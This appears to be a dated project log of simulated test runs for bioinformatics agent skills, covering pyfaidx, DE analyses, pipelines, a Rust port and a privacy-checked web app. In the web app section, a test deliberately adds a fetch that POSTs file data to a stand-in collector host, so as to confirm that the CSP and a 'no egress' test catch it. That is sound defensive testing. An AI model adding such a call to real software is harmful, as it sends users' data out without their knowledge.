# Smoke test, 26 Oct 2026

These notes are a dated record of test runs. They predate the 0.4.2 plain-words rewrite of the skills, so quoted skill wording may since have changed (check `skills/` for current text).

Three kinds of work were run end to end in scratch directories by subagents that followed the skills as written and answered each question with the skill's own recommendation. These are simulated runs with no real human, in Python only (R was not installed), and nothing was written to GitHub.

| Kind | Task | Result |
| --- | --- | --- |
| Maintenance | pyfaidx: issue #250 was already closed and declined, so a zero-length BED interval bug (`chr1 0 0` treated as the whole contig) was found and fixed instead | Harness that records current behaviour green before and after, and red under a deliberate mutation (breaking the code on purpose to confirm the tests notice). 8 new tests red then green. The fix covers four output modes only; the review found follow-ups |
| Analysis then Figures | pasilla knock-down vs control | Library type is crossed with condition, with no confound found. 1,113 differentially expressed (DE) genes at adjusted p < 0.05 with a design of library type plus condition, but the count ranges from 481 to 1,547 when one sample is dropped. 7 samples in the package against 6 stated accessions |
| Reproduction | Himes 2014 (airway counts) | Table 1: 17 of 17 genes recovered with the same direction. Table S3 recall 98.7%. The 316-gene count diverged (3,893 found). The supplementary table's fold-change sign is reversed in all 316 rows |

## What the skills added

- The script with a mutation check made "change nothing else" verifiable.
- The `bio-conventions` zero-length row exposed the silent whole-contig mask.
- The preference order for independent checks stopped the agent copying bedtools output, which aborts on `0 0`.
- Targets fixed in advance kept the Reproduction result honest.
- Fixing the model in a decision record first, plus re-running with each sample dropped in turn (leave-one-out), exposed the fragile DE count.
- None of the agents judged that the skills improved the analysis itself.

## Overhead

- The Maintenance route took about five times longer than a direct fix (about 10 minutes), with a better-evidenced result.
- 15 to 25 simulated questions per task, some asked up to three times.
- About a third of the process (glossary seeding, GitHub labels for scratch repos, competitor searches) had no bearing on the result.

## Second round: Package, Pipeline, Rust tool and the light path

The light path is the shorter route that skips `/bio-setup`.

| Kind | Task | Result |
| --- | --- | --- |
| Package | VCF vs GIAB HG002 v4.2.1 chr20 slice, precision and recall CLI | SNV counts 2,655/60/100 matched the simulator's expected values exactly; bedtools agreed on region membership; two mutations turned the suite red. Indels, genotype matching and a hap.py comparison not run. Review found FILTER, duplicates, silent contig mismatch and sample handling |
| Pipeline | Nextflow, nf-core sarscov2 reads, per-sample mapped counts | Runs in 11 to 13 s warm; nf-test about 40 s. A synthetic small test input file with distinct known truth per sample caught a sample-ID swap and flagstat double-counting a chimeric read. Resume and Singularity not tested |
| Rust tool | samtools flagstat port (noodles), reference samtools 1.21 by digest | Lines 1 to 8 byte-identical on 24 test files and a 4,096-flag sweep; comparison against samtools found single-precision percentages and a noodles `@HD VN:1` rejection. Lines 9 to 16, benchmark and thread checks not run |
| Light path | pasilla Analysis then Figures | 7 questions and 22 files against about 25 and 51 for the full run, with the same result and caveat. It works only because `/bio-explore` keeps the controls |

Across all the earlier kinds (seven then in the set; Web app came later) the agents put the overhead at roughly 5 to 8 times a direct build. The verification parts paid for themselves; the ceremony (glossary seed, labels, unaccepted decision record drafts, the setup interview) did not.

## Third round: re-test of the light path and the Pipeline kind

Both re-tests, run by agents that had not seen the earlier output, found every earlier problem resolved as written. The light path (airway, no `/bio-setup`) took 3 questions and about 11 required files and still ran the design check, positive controls (known true signals) and leave-one-out, because `/bio-explore` and `/bio-figure` enforce them. The Pipeline run followed all the revised text, including no-remote mode, and its hand-written test files and independent recounts caught a parser bug and a `-resume` cache bust. The small remaining friction was fixed.

## Fourth round: revised `bio-explore` and `bio-figure`

Both skills were rewritten after a survey of best practice. Two re-tests (full-path pasilla, light-path airway) showed clearly better rigour: negative controls with hit counts, intervals, a stated robustness range and no escalation of a fragile count with intact controls. Figures improved on checkable defects (capped axes, no legend over data, no label collisions). The full-path figure had four panels and was too busy, so the main figure is now limited to three panels that carry the claim, with QC and robustness in a supplement. `figqc.py` was also fixed (leader-line labels no longer flagged as overlaps, skipped dense layers reported, overhanging text flagged).

## Web app case, 5 Nov 2026

This is a mechanical check of the starter skeleton that `bio-webapp` describes, not a simulated agent run through the skills, so it does not show that an agent produces such a starter skeleton. It shows only that the test that no data leaves the browser passes when the app is clean and fails when a third-party request is added.

What ran, in a copy of the scratch app (Vite, React, TypeScript, Playwright; Chromium; Content Security Policy (CSP) `default-src 'self'; connect-src 'self'; img-src 'self' data:`), using only that test (`npx playwright test tests/app.spec.ts -g "no egress"`) after `npm run build`:

| Case | Change | Result |
| --- | --- | --- |
| Clean, CSP present | none | Pass (1 test, about 1.6 s) |
| Third-party request, CSP present | `fetch("https://collector.example.invalid/upload", { method: "POST", body: text })` added to the file handler | Fail. No `request` event; two console messages, one naming `connect-src 'self'` and one saying the fetch was refused by the Content Security Policy |
| Third-party request, CSP relaxed to `default-src * data: 'unsafe-inline'` | same fetch | Fail. Two `request`/`requestfailed` events for `https://collector.example.invalid/upload` |

The `.invalid` host cannot resolve, and the body was a toy test input. The original scratch app was not edited.

Not run: the other tests in the scratch app; the offline check (`setOffline`) and the visible privacy statement assertion, which this test does not contain; the case with the CSP wholly absent; the Pages workflow; any run of the skills by an agent or a person.

## Simulated `/bio-scope` runs on web app prompts, 5 Nov 2026

Four prompts were given to agents told to follow `/bio-scope` as written, in scratch directories, with nothing written to GitHub. No customer data was used; the prompts are paraphrased.

| Run | Prompt (paraphrase) | Classification reached | Result |
| --- | --- | --- | --- |
| a | A static page on GitHub Pages to filter and browse called DSB hotspots from 12 public cell-line TSVs (hg38) by gene and chromosome, with a locus view | Web app (results explorer), runner-up Figures | Pass. Most checklist items were recorded as open questions rather than answered; decision record 0001 (client-side only) drafted, scoping note written |
| b | A public page where a typed spacer returns GC content, a rough Tm and a homopolymer warning | Web app (public calculator), runner-up Package | Pass. Three decision records and a scoping note |
| c | A customer portal with login, BAM upload, server-side analysis and a browser dashboard | Pipeline, with the portal flagged as uncovered by any workflow | Pass. Web app rejected for the right reasons; the uncovered part was recorded and left to a human |
| d | Load a 30 GB BAM in the browser, call DSB signal clusters and show them along the genome | Analysis, then Package or Rust tool, then a small Web app results explorer for the BED output | Pass. The BAM exclusion was stated and the request split |

All four met the issue's classification criteria. What each exposed:

- **a and b:** with no `.bio-skills.yaml`, Phase 0 said to stop unless the user took the light path, but light never applies to a Web app. The agents assumed full or restricted and noted the gap. The scoping-note template did not list Web app, and the Web app checklist did not say to read `bio-webapp`.
- **c and d:** requests that fit the Web app row on the surface but hit its exclusions (backend, accounts, customer data on a server, BAM) were handled correctly, but only by judgement, because the skill said nothing. In d the decision record could not be written from the template because the scratch repo had no `docs/decisions`.

Fixes, each with a check in `scripts/check-skills.sh` seen failing before it passed:

1. Phase 0 says what to do for Web app, Package, Rust tool and Pipeline without a config: suggest `/bio-setup`, and if declined continue as restricted and record that no config exists.
2. Phase 1 step 3 lists Web app among the workflows that are full only.
3. The scoping-note template lists Web app and maps `/bio-spec` to it.
4. The Web app checklist tells the agent to read `bio-webapp`.
5. A new Phase 1 step 5 covers a request that fits the Web app row but hits its exclusions: say so, name the closest workflows, ask whether to re-scope, and if nothing fits record it as uncovered and stop.
6. The Web app decision record points to `skills/bio-setup/references/decision-template.md` when the repo has no `docs/decisions`.

What was simulated and what was not:

- Each prompt was run once, by a lower-effort agent, so the results are single samples.
- The agents answered their own questions, so this tests the skill text, not human use.
- Prior-art lookups were skipped; candidates were named from memory and marked unverified.
- No data files existed, so `bio-inspect-data` and the data-policy path were not exercised.
- `/bio-spec`, `/bio-tickets` and `/bio-implement` were not run.
- The six fixes were not re-run. The checks only confirm the statements are present in the right files.

## Generalisation review, 9 Nov 2026

All 28 skills were audited for hard-coded assumptions (language, engine, tracker, compute, data type, agent, platform, regulation) and generalised: project type `other` with a stack contract, a tracker adapter (GitHub, GitLab, files), an engine-neutral pipeline contract, an `execution` block, a versioned `reference` of kind genome, database or none, and harness-neutral wording.

Two simulated runs followed the revised skills: a Perl, GitLab, Slurm and Apptainer user (no Docker, no GitHub) on the pasilla count table, which built a count-QC tool with 54 passing tests and an awk and Python comparison; and a GNU Make pipeline on public nf-core reads with a declared GitLab project that had no remote. The skills were followable, and the gaps found (mainly the no-remote tracker case, conflicting `open` and `restricted` recommendations, and how the contract applies to shell and Make pipelines) were fixed. Tracker commands were printed, not run. Not tested: any Slurm or Apptainer step, Julia, WDL or CWL, and agents other than Claude Code.

## Fixes applied

The text changes to the skills from these runs are now in `skills/` and their git history; they are not repeated here. The README and design doc agree that a short `/bio-scope` pass runs first.

## Open

- **Second-round fixes** (light path start and data-policy rules, no-remote mode, review isolation and blockers, benchmarking and port checklists, nextflow skill refresh) are applied but untested.
- **Not smoke-tested:** the R stack, Singularity, resume after failure, and the later tickets of each build kind. The remote-repository commands were printed, not run.
- **Weak independent check:** the pyfaidx fix's expected values were signed off only by the agent, and its follow-ups are unresolved. This was a test of the skills, not a contribution to pyfaidx.

## Scratch-app verification notes for bio-webapp, 5 Nov 2026

These run logs were moved out of `skills/bio-webapp/SKILL.md` (issue 14). They record what was run on throwaway scratch apps while the skill was written, and what was not. They are not a simulated agent run through the skills.

**Feedback loop (Commands).** Verified end to end on a scratch starter skeleton: the build took about 1 s and the Playwright test about 2 s.

**CSP console messages (test that no data leaves the browser).** With a strict CSP in place a blocked third-party fetch produced only console messages and no `request` event, and a request-only listener passed while the app was trying to send data out (observed on a scratch starter skeleton, Chromium via Playwright). With the CSP absent the same fetch does appear as a request.

**Header delivery (Privacy controls).** Verified on a scratch starter skeleton: the same policy delivered as a header (meta tag removed) lets the app work and blocks a deliberate third-party fetch, and the test goes red on it via the console message.

**Verified on a scratch app (provenance).** A 2-line BED with a hand-written provenance JSON passed 2 Vitest cases and 1 Playwright test; the full scratch suite was 23 Vitest and 5 Playwright tests, all green. Changing one coordinate in the data file without touching the record turned the checksum Vitest case and the Playwright test red; restoring turned both green. The Playwright test was not run red before the display was added; the red evidence is the mutation.

**Verified on a scratch app (differential).** A union-of-covered-bases scorer was compared with `bedtools merge` (v2.31.1) plus awk on a 9-line test file with overlap, nesting, a book-ended pair, a zero-length interval and two contigs. It failed first (function missing) and passed after (20 Vitest cases in the app, 1 of them the comparison). Counting overlaps twice turned it red, and so did a length off by one; restoring turned the suite green again.

**Measured on the scratch app (Rust and WebAssembly trigger).** Node, Apple silicon, synthetic 24.7 MB BED of 1 million lines: TypeScript parse took about 375 ms and scoring about 145 ms; a Rust scorer in WebAssembly took about 5 ms, including copying input. Parse dominates, and the whole path is far under the 2 s default at near the size limit, so on that input the trigger is not met and TypeScript stays. This is a Node timing, not a browser one.

**Verified on the scratch app (WASM).** A 20 KB Rust module built with the `wasm32-unknown-unknown` target (no `wasm-pack`, which was not installed) returned the same value as the bedtools-derived expected value when loaded under the `script-src 'self' 'wasm-unsafe-eval'` policy, and instantiation failed under the default policy. Chromium via Playwright, 2 tests. A full `wasm-pack` or `wasm-bindgen` build was not run.

**Verified on a scratch app (coordinates).** 19 Vitest cases and 2 Playwright tests passed against a toy build with hand-worked expected values (first base at 0 px, last base at 499.5 px on a 500 px view of a 1000 base contig, flipped view mirrored). Breaking the 1-based shift and the flip together turned 7 tests red (applied together, not separately). A toy build keeps the test input free of unverified real coordinates.

**Verified on a scratch app (accessibility).** Chromium via Playwright, copied from the coordinates and provenance scratch app: 38 Vitest cases and 10 Playwright tests passed. Tests written first and seen red: the contrast test (module missing), the four line-and-column error cases, and the before-upload, swap and non-colour Playwright tests; the keyboard and labels test passed on first run (native controls), so it was not red first. Mutations seen red: lightening the BSB orange to `#F09070` failed the 3:1 contrast case; `outline: none` failed the keyboard test; a literal colour in a component failed the swap test; all restored to green. Computed ratios against each background: default tokens text 17.40:1, muted 7.00:1, accents 5.19, 3.87 and 3.42:1; BSB example text 16.29:1, muted 5.07:1, Orange 3.03:1 (marks only, it fails 4.5:1 for text), Magenta 4.98:1, Purple 6.44:1. Not run: a screen reader, a colour-vision simulation, Firefox or WebKit, a bundled DM Sans font file (the system fallback was used), and an automated audit such as axe.

**Verified on a scratch app (deploy).** From the accessibility scratch app: `npm ci`, 38 Vitest cases and a build with `BASE_PATH=/myrepo/` passed, and the build contained `csp-header.txt` and the meta tag. All 10 Playwright tests (including the test that no data leaves the browser) passed against `vite preview --base /myrepo/`, and also with the default relative base served at `/` and at `/other/`. A build made for `/myrepo/` but tested at `/` failed 8 of 10 tests, so a base path mistake turns the suite red. The workflow YAML was parsed (two jobs, steps in the order of the workflow in the deploy reference) but was not linted (checked by a style and error checker): `actionlint` was not installed. The workflow was not run, nothing was pushed, and no real GitHub Pages deploy, `actions/*` action behaviour or Pages meta-tag behaviour on the live site was tested. The meta-tag-only weakness is from the platform's lack of header support, not measured here.
